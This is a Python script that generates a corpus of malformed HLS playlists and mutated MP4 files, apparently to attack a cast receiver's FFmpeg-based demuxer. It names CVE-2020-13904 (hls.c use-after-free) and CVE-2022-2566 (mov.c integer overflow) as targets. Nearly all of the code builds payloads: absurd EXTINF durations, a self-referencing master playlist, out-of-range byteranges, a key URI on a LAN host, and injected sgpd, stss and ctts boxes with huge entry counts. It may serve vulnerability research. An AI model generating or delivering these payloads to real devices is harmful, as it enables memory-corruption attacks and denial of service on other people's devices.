#!/usr/bin/env python3
"""gen6.py - HLS/playlist + mov.c-targeted payloads.

Hypothesis: cast_shell 3.78 uses Chromium's FFmpegDemuxer, which contains
libavformat's HLS demuxer and mov.c. A LOAD with an .m3u8 content type reaches
the playlist parser WITHOUT any JS/page. Targets:
  CVE-2020-13904  libavformat/hls.c   UAF via malformed EXTINF
  CVE-2022-2566   libavformat/mov.c   integer overflow -> undersized alloc
                  (build_open_gop_key_points, malformed sync/sample tables)
Also covers master-playlist recursion and segment-list abuse classes.
"""
import json, os, struct, subprocess

BASE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(BASE, "corpus6")
os.makedirs(OUT, exist_ok=True)
SRC = "/tmp/c6src"; os.makedirs(SRC, exist_ok=True)
MAN = {}

def ff(name, args):
    p = os.path.join(SRC, name)
    args = list(args)
    if args and args[-1] == "-": args[-1] = p
    subprocess.run(["ffmpeg","-y","-loglevel","error"]+args,
                   capture_output=True, text=True, errors="replace")
    return p if os.path.exists(p) and os.path.getsize(p) > 0 else None

def wr(mid, fname, ctype, cls, data, note):
    if isinstance(data, str): data = data.encode()
    open(os.path.join(OUT, fname),"wb").write(data)
    MAN[mid] = {"file": fname, "ctype": ctype, "class": cls, "note": note}

def main():
    seg = ff("seg.ts", ["-f","lavfi","-i","sine=frequency=440:duration=2",
                        "-c:a","aac","-f","mpegts","-"])
    vseg = ff("vseg.mp4", ["-f","lavfi","-i","testsrc=size=320x240:rate=15:duration=2",
                           "-c:v","libx264","-movflags","+faststart","-f","mp4","-"])
    json.dump({"seg":seg,"vseg":vseg}, open(os.path.join(OUT,"_src.json"),"w"))

    # ---------- HLS playlist classes ----------
    # H1: EXTINF with absurd/negative/huge duration (CVE-2020-13904 UAF class)
    wr("h1_extinf_neg","h1_extinf_neg.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXTINF:-1,-1\n#EXT-X-TARGETDURATION:9999999\n"
       "#EXTINF:-999999999.5\nseg.ts\n#EXTINF:-0\nseg.ts\n#EXT-X-ENDLIST\n",
       "EXTINF negative/absurd durations (hls.c EXTINF parse)")
    wr("h2_extinf_huge","h2_extinf_huge.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:99999999\n"
       "#EXTINF:1e308,\nseg.ts\n#EXTINF:nan\nseg.ts\n#EXTINF:inf\nseg.ts\n"
       "#EXT-X-ENDLIST\n",
       "EXTINF 1e308/nan/inf")
    wr("h3_targetdur_zero","h3_targetdur_zero.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:0\n#EXTINF:0,\nseg.ts\n"
       "#EXTINF:0,\nseg.ts\n#EXT-X-ENDLIST\n",
       "TARGETDURATION:0 with zero-length segments (div-by-zero)")
    # H4: no ENDLIST -> infinite playlist loop (hang/livelock oracle)
    wr("h4_no_endlist","h4_no_endlist.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:2\n#EXTINF:2,\nseg.ts\n"
       "#EXTINF:2,\nseg.ts\n",
       "No ENDLIST, no media sequence -> infinite reload (livelock oracle)")
    # H5: master playlist recursion
    wr("h5_master_recurse","h5_master_recurse.m3u8","application/vnd.apple.mpegurl","hls",
       "#EXTM3U\n#EXT-X-VERSION:4\n"
       "#EXT-X-MEDIA:TYPE=AUDIO,GROUP-ID=\"a\",NAME=\"a\",DEFAULT=YES,"
       "URI=\"h5_master_recurse.m3u8\"\n"
       "#EXT-X-STREAM-INF:BANDWIDTH=1000,CODECS=\"mp4a.40.2\"\n"
       "h5_master_recurse.m3u8\n",
       "Master playlist referencing itself (recursion/stack)")
    # H6: BYTERANGE abuse
    wr("h6_byterange","h6_byterange.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:4\n#EXT-X-TARGETDURATION:2\n#EXT-X-MAP:URI=\"vseg.mp4\","
       "BYTERANGE=\"999999999@999999999\"\n#EXTINF:2,\n#EXT-X-BYTERANGE:99999999@88888888\n"
       "vseg.mp4\n#EXT-X-ENDLIST\n",
       "EXT-X-MAP/BYTERANGE offsets far past EOF")
    # H7: many segments / segment list bomb
    wr("h7_many_segs","h7_many_segs.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:2\n"
       + "".join("#EXTINF:2,\nseg.ts\n" for _ in range(4000)) + "#EXT-X-ENDLIST\n",
       "4000-segment playlist (list handling)")
    # H8: broken/unterminated playlist mid-line
    wr("h8_trunc","h8_trunc.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXTINF:2,\nseg.ts\n#EXT-X-KEY:METHOD=AES-128,URI=\"",
       "Truncated mid EXT-X-KEY attribute list")
    # H9: EXT-X-KEY with remote URI + absurd IV length
    wr("h9_key_iv","h9_key_iv.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:2\n"
       "#EXT-X-KEY:METHOD=AES-128,URI=\"http://192.168.9.72:8088/key.bin\","
       "IV=0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF\n"
       "#EXTINF:2,\nseg.ts\n#EXT-X-ENDLIST\n",
       "EXT-X-KEY 32-byte IV on AES-128 (IV length confusion)")
    # H10: DISCONTINUITY loop
    wr("h10_discontinuity","h10_discontinuity.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-TARGETDURATION:2\n"
       + ("#EXT-X-DISCONTINUITY\n#EXTINF:2,\nseg.ts\n"*200) + "#EXT-X-ENDLIST\n",
       "200 discontinuity markers (sequence-number confusion)")
    # H11: media sequence mismatch
    wr("h11_media_seq","h11_media_seq.m3u8","application/x-mpegURL","hls",
       "#EXTM3U\n#EXT-X-VERSION:3\n#EXT-X-MEDIA-SEQUENCE:999999999\n"
       "#EXT-X-TARGETDURATION:2\n#EXTINF:2,\nseg.ts\n#EXTINF:2,\nseg.ts\n#EXT-X-ENDLIST\n",
       "MEDIA-SEQUENCE far offset")

    # ---------- mov.c / CVE-2022-2566 targeted (sample-to-group sync tables) ----------
    if vseg:
        base = bytearray(open(vseg,"rb").read())
        def find(buf, tag, start=0, end=None, depth=0):
            CONT={b"moov",b"trak",b"mdia",b"minf",b"stbl",b"stsd",b"udta"}
            end=len(buf) if end is None else end
            i=start
            while i+8<=end:
                size=struct.unpack_from(">I",buf,i)[0]
                t=bytes(buf[i+4:i+8])
                if size==1: size=struct.unpack_from(">Q",buf,i+8)[0]
                if size<8: break
                if t==tag: return i,size
                if t in CONT and depth<8:
                    o,sz=find(buf,tag,i+8,min(i+size,end),depth+1)
                    if o is not None: return o,sz
                i+=size
            return None,None
        # M1: sgpd (sample group description) with huge group count -> undersized calloc
        sgpd = bytearray(b"\x00\x00\x00\x1csgpd") + bytes([0,0,0,1]) + b"segr"
        sgpd += struct.pack(">I", 0x00ffffff)   # grouping_type entry_count huge
        moov_i, moov_sz = find(base, b"moov")
        if moov_i is not None:
            mut = bytearray(base[:moov_i+moov_sz-8]) + sgpd + bytearray(base[moov_i+moov_sz-8:])
            wr("m1_sgpd_calloc","m1_sgpd_calloc.mp4","video/mp4","mov-c",mut,
               "CVE-2022-2566 class: injected sgpd with entry_count 0xffffff")
        # M2: subs (subtitle sample index) with absurd entry counts
        subs = bytearray(b"\x00\x00\x00\x14subs") + struct.pack(">I", 0x0000ffff)
        if moov_i is not None:
            mut = bytearray(base[:moov_i+moov_sz-8]) + subs + bytearray(base[moov_i+moov_sz-8:])
            wr("m2_subs_overflow","m2_subs_overflow.mp4","video/mp4","mov-c",mut,
               "subs box with entry_count 0xffff")
        # M3: stss sync-sample list beyond sample count
        stss = bytearray(b"\x00\x00\x00\x10stss") + struct.pack(">I", 0x00ffffff)
        if moov_i is not None:
            mut = bytearray(base[:moov_i+moov_sz-8]) + stss + bytearray(base[moov_i+moov_sz-8:])
            wr("m3_stss_overflow","m3_stss_overflow.mp4","video/mp4","mov-c",mut,
               "stss entry_count 0xffffff (sync-table OOB)")
        # M4: ctts (composition offsets) huge count
        ctts = bytearray(b"\x00\x00\x00\x10ctts") + struct.pack(">I", 0x00ffffff)
        if moov_i is not None:
            mut = bytearray(base[:moov_i+moov_sz-8]) + ctts + bytearray(base[moov_i+moov_sz-8:])
            wr("m4_ctts_overflow","m4_ctts_overflow.mp4","video/mp4","mov-c",mut,
               "ctts entry_count 0xffffff")
        # M5: free large box before moov (offset-shift / reparse)
        if moov_i is not None:
            filler = bytearray(b"\x00\x00\x00\x10free") + bytes(8)
            mut = bytearray(base[:moov_i]) + filler + bytearray(base[moov_i:])
            wr("m5_offset_shift","m5_offset_shift.mp4","video/mp4","mov-c",mut,
               "free box inserted before moov (chunk-offset shift)")

    json.dump(MAN, open(os.path.join(OUT,"manifest.json"),"w"), indent=1)
    print(f"gen6: {len(MAN)} payloads -> {OUT}")
    for k in sorted(MAN): print(" ", k, MAN[k]["class"], "|", MAN[k]["note"])

if __name__ == "__main__":
    main()
